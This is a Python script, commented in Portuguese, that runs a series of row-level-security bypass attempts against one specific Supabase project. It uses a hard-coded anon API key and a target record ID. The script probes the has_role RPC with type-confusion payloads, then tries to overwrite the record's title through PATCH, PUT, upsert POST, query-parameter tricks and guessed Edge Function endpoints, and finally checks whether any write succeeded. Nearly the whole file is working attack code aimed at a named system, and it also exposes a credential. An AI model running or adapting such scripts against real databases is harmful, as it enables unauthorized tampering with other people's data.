#!/usr/bin/env python3
"""
Bypass Ultra Avançado - Técnicas Mais Agressivas
Tenta todas as formas possíveis de burlar RLS
"""

import requests
import json
import time
from datetime import datetime

class BypassUltraAvancado:
    """Técnicas ultra avançadas de bypass"""
    
    def __init__(self):
        self.supabase_url = "https://dmvpriuluozoqrrssyfk.supabase.co"
        self.anon_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRtdnByaXVsdW96b3FycnNzeWZrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjAyNzM1MDEsImV4cCI6MjA3NTg0OTUwMX0.InkNy4dpzg-oZ_Xh250xkJZ01DO2GOu0upnkzZNKFdM"
        self.caso_id = "688826f8-fe84-4813-9b65-2b0dca711aa4"
        self.sucessos = []
    
    def print_header(self, title: str):
        print("\n" + "="*80)
        print(f"🔥 {title}")
        print("="*80)
    
    def estrategia_1_explorar_has_role(self):
        """Explora a função RPC has_role para ver se pode ser usada para bypass"""
        self.print_header("ESTRATÉGIA 1: Explorar Função RPC has_role")
        
        print("\n📋 A função has_role existe - vamos tentar explorá-la...")
        
        # Diferentes payloads para has_role
        payloads = [
            {"role": "admin"},
            {"role": "service_role"},
            {"role": "authenticated"},
            {"role": "anon"},
            {"role": "authenticator"},
            {"role": True},  # Boolean
            {"role": 1},  # Number
            {"role": None},  # Null
            {"role": {"bypass": True}},  # Object
            {"role": ["admin", "service_role"]},  # Array
        ]
        
        for i, payload in enumerate(payloads, 1):
            print(f"\n📌 Teste {i}: {payload}")
            try:
                response = requests.post(
                    f"{self.supabase_url}/rest/v1/rpc/has_role",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json=payload,
                    timeout=10
                )
                
                print(f"   Status: {response.status_code}")
                print(f"   Response: {response.text[:200]}")
                
                if response.status_code == 200:
                    try:
                        result = response.json()
                        if result == True or result == [True]:
                            print(f"   🔴 RETORNOU TRUE! Pode ter permissão!")
                    except:
                        pass
            except Exception as e:
                print(f"   ❌ Erro: {e}")
    
    def estrategia_2_tentar_editar_com_has_role_true(self):
        """Tenta editar caso assumindo que has_role retorna true"""
        self.print_header("ESTRATÉGIA 2: Editar Após has_role Retornar True")
        
        print("\n📋 Se has_role retornar true, tentamos editar...")
        
        # Primeiro verificar has_role
        try:
            response_role = requests.post(
                f"{self.supabase_url}/rest/v1/rpc/has_role",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'Content-Type': 'application/json'
                },
                json={"role": "admin"},
                timeout=10
            )
            
            print(f"has_role('admin'): {response_role.text}")
            
            # Tentar editar imediatamente após
            time.sleep(0.5)
            
            payload_edit = {
                "title": f"EDITADO APÓS HAS_ROLE - {datetime.now().strftime('%H:%M:%S')}"
            }
            
            # Múltiplas tentativas com diferentes estratégias
            estrategias = [
                {
                    "headers": {
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json',
                        'Prefer': 'return=representation',
                        'X-Has-Role': 'admin'
                    }
                },
                {
                    "headers": {
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json',
                        'Prefer': 'return=representation',
                        'X-Role-Check': 'true'
                    }
                }
            ]
            
            for i, estrategia in enumerate(estrategias, 1):
                print(f"\n📌 Tentativa {i}...")
                try:
                    response = requests.patch(
                        f"{self.supabase_url}/rest/v1/cases?id=eq.{self.caso_id}",
                        headers=estrategia["headers"],
                        json=payload_edit,
                        timeout=10
                    )
                    
                    print(f"   Status: {response.status_code}")
                    print(f"   Response: {response.text[:200]}")
                    
                    if response.status_code == 200 and response.text != "[]":
                        print(f"   🔴 SUCESSO!")
                        return True
                except Exception as e:
                    print(f"   ❌ Erro: {e}")
        
        except Exception as e:
            print(f"❌ Erro: {e}")
        
        return False
    
    def estrategia_3_tentar_editar_via_put(self):
        """Tenta editar usando PUT em vez de PATCH"""
        self.print_header("ESTRATÉGIA 3: Tentar Editar via PUT")
        
        # Obter caso completo primeiro
        try:
            response_get = requests.get(
                f"{self.supabase_url}/rest/v1/cases?id=eq.{self.caso_id}",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}'
                },
                timeout=10
            )
            
            if response_get.status_code == 200:
                caso = response_get.json()[0]
                
                # Modificar título
                caso['title'] = f"EDITADO VIA PUT - {datetime.now().strftime('%H:%M:%S')}"
                
                print(f"📌 Tentando PUT com caso completo...")
                
                response_put = requests.put(
                    f"{self.supabase_url}/rest/v1/cases?id=eq.{self.caso_id}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json',
                        'Prefer': 'return=representation'
                    },
                    json=caso,
                    timeout=10
                )
                
                print(f"Status: {response_put.status_code}")
                print(f"Response: {response_put.text[:200]}")
                
                if response_put.status_code == 200 and response_put.text != "[]":
                    print(f"🔴 SUCESSO COM PUT!")
                    return True
        except Exception as e:
            print(f"❌ Erro: {e}")
        
        return False
    
    def estrategia_4_tentar_editar_via_post_com_id(self):
        """Tenta editar usando POST com ID no body"""
        self.print_header("ESTRATÉGIA 4: Tentar Editar via POST com ID")
        
        payload = {
            "id": self.caso_id,
            "title": f"EDITADO VIA POST - {datetime.now().strftime('%H:%M:%S')}"
        }
        
        print(f"📌 Tentando POST com ID no body...")
        
        try:
            response = requests.post(
                f"{self.supabase_url}/rest/v1/cases",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'Content-Type': 'application/json',
                    'Prefer': 'resolution=merge-duplicates,return=representation'
                },
                json=payload,
                timeout=10
            )
            
            print(f"Status: {response.status_code}")
            print(f"Response: {response.text[:200]}")
            
            if response.status_code in [200, 201]:
                print(f"🔴 POSSÍVEL SUCESSO!")
                return True
        except Exception as e:
            print(f"❌ Erro: {e}")
        
        return False
    
    def estrategia_5_tentar_upsert(self):
        """Tenta usar UPSERT (merge)"""
        self.print_header("ESTRATÉGIA 5: Tentar UPSERT (Merge)")
        
        payload = {
            "id": self.caso_id,
            "title": f"UPSERT TEST - {datetime.now().strftime('%H:%M:%S')}",
            "slug": "agencia-besouro"  # Slug existente
        }
        
        print(f"📌 Tentando UPSERT...")
        
        try:
            response = requests.post(
                f"{self.supabase_url}/rest/v1/cases",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}',
                    'Content-Type': 'application/json',
                    'Prefer': 'resolution=merge-duplicates,return=representation'
                },
                json=payload,
                timeout=10
            )
            
            print(f"Status: {response.status_code}")
            print(f"Response: {response.text[:200]}")
            
            if response.status_code in [200, 201]:
                try:
                    result = response.json()
                    if result and len(result) > 0:
                        print(f"🔴 UPSERT FUNCIONOU!")
                        print(f"Dados: {json.dumps(result[0] if isinstance(result, list) else result, indent=2)[:300]}")
                        return True
                except:
                    pass
        except Exception as e:
            print(f"❌ Erro: {e}")
        
        return False
    
    def estrategia_6_tentar_editar_via_query_params(self):
        """Tenta editar usando query parameters"""
        self.print_header("ESTRATÉGIA 6: Tentar Editar via Query Parameters")
        
        # Tentar diferentes formatos de query
        queries = [
            f"id=eq.{self.caso_id}&title=EDITADO+VIA+QUERY",
            f"id=eq.{self.caso_id}&select=*&title=EDITADO",
        ]
        
        for query in queries:
            print(f"\n📌 Query: {query}")
            try:
                response = requests.patch(
                    f"{self.supabase_url}/rest/v1/cases?{query}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json',
                        'Prefer': 'return=representation'
                    },
                    json={},
                    timeout=10
                )
                
                print(f"   Status: {response.status_code}")
                print(f"   Response: {response.text[:200]}")
            except Exception as e:
                print(f"   ❌ Erro: {e}")
    
    def estrategia_7_tentar_editar_via_edge_function_custom(self):
        """Tenta criar/modificar via Edge Function customizada"""
        self.print_header("ESTRATÉGIA 7: Tentar via Edge Function Customizada")
        
        # Tentar diferentes nomes de Edge Functions
        funcoes = [
            "update-case",
            "edit-case",
            "modify-case",
            "admin-update-case",
            "cases-update",
            "updateCases"
        ]
        
        payload = {
            "id": self.caso_id,
            "title": f"EDITADO VIA EDGE FUNCTION - {datetime.now().strftime('%H:%M:%S')}"
        }
        
        for funcao in funcoes:
            print(f"\n📌 Tentando: {funcao}")
            try:
                response = requests.post(
                    f"{self.supabase_url}/functions/v1/{funcao}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json=payload,
                    timeout=5
                )
                
                if response.status_code != 404:
                    print(f"   Status: {response.status_code}")
                    print(f"   Response: {response.text[:200]}")
                    if response.status_code == 200:
                        print(f"   🔴 FUNÇÃO ENCONTRADA E FUNCIONOU!")
                        return True
            except:
                pass
    
    def verificar_se_modificou(self):
        """Verifica se algum dado foi modificado"""
        self.print_header("VERIFICAÇÃO FINAL")
        
        try:
            response = requests.get(
                f"{self.supabase_url}/rest/v1/cases?id=eq.{self.caso_id}",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}'
                },
                timeout=10
            )
            
            if response.status_code == 200:
                caso = response.json()[0]
                titulo = caso.get('title', '')
                
                print(f"Título atual: {titulo}")
                
                if any(palavra in titulo for palavra in ["EDITADO", "HACKED", "TEST", "UPSERT"]):
                    print(f"\n🔴 DADOS FORAM MODIFICADOS!")
                    print(f"✅ Exploração teve sucesso!")
                    return True
                else:
                    print(f"\n✅ Dados não foram modificados")
                    print(f"✅ RLS está protegendo adequadamente")
        except Exception as e:
            print(f"❌ Erro: {e}")
        
        return False
    
    def executar_todas_estrategias(self):
        """Executa todas as estratégias"""
        print("\n" + "🔥"*40)
        print("BYPASS ULTRA AVANÇADO - TÉCNICAS MAIS AGRESSIVAS")
        print("🔥"*40)
        print("\n⚠️  Testando todas as formas possíveis de bypass\n")
        
        self.estrategia_1_explorar_has_role()
        time.sleep(1)
        
        self.estrategia_2_tentar_editar_com_has_role_true()
        time.sleep(1)
        
        self.estrategia_3_tentar_editar_via_put()
        time.sleep(1)
        
        self.estrategia_4_tentar_editar_via_post_com_id()
        time.sleep(1)
        
        self.estrategia_5_tentar_upsert()
        time.sleep(1)
        
        self.estrategia_6_tentar_editar_via_query_params()
        time.sleep(1)
        
        self.estrategia_7_tentar_editar_via_edge_function_custom()
        
        # Verificar se algo funcionou
        time.sleep(2)
        self.verificar_se_modificou()
        
        print("\n" + "="*80)
        print("✅ TODAS AS ESTRATÉGIAS TESTADAS")
        print("="*80)


def main():
    import time
    bypass = BypassUltraAvancado()
    bypass.executar_todas_estrategias()


if __name__ == "__main__":
    main()

